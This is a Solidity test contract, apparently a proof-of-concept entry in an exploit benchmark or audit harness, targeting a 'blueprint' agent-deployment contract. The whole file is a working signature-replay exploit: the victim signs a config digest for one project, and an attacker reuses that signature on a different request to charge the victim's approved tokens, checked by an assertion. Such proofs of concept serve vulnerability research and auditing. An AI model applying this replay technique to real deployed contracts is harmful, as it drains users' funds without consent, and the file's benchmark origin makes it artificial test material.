// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_420_L06_r1 is ExhibitHarness {
    address victim;
    address attacker;
    bytes32 projectId2;
    uint256 constant VICTIM_PK = 0xA11CE;
    uint256 constant CREATE_COST = 100e18;
    uint256 constant UPDATE_COST = 10e18;

    function exploit() internal override {
        victim = vm.addr(VICTIM_PK);
        attacker = address(0xB0B);
        projectId2 = bytes32(uint256(0x1234));

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        _setup();
        bytes32 requestID2 = _createRequests();
        _pickup(projectId2, requestID2);

        bytes memory sig = _sign();
        uint256 beforeBal = mockToken.balanceOf(victim);

        vm.prank(attacker);
        blueprint.updateWorkerDeploymentConfigWithSig(
            address(mockToken), projectId, requestID2, "config", sig
        );

        uint256 afterBal = mockToken.balanceOf(victim);
        assertEq(beforeBal - afterBal, UPDATE_COST, "victim not charged");
    }

    function _setup() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), CREATE_COST);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), UPDATE_COST);
        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);
    }

    function _createRequests() private returns (bytes32 requestID2) {
        vm.startPrank(victim);
        blueprint.createAgentWithToken(projectId, "proposal1", address(0), "url", address(mockToken));
        requestID2 = blueprint.createAgentWithToken(projectId2, "proposal2", address(0), "url", address(mockToken));
        vm.stopPrank();
    }

    function _pickup(bytes32 pid, bytes32 requestID) private {
        vm.prank(workerAddress);
        blueprint.submitDeploymentRequest(pid, requestID);
    }

    function _sign() private view returns (bytes memory) {
        bytes32 digest = blueprint.getRequestDeploymentDigest(projectId, "config", "app.crestal.network");
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(VICTIM_PK, digest);
        return abi.encodePacked(r, s, v);
    }
}
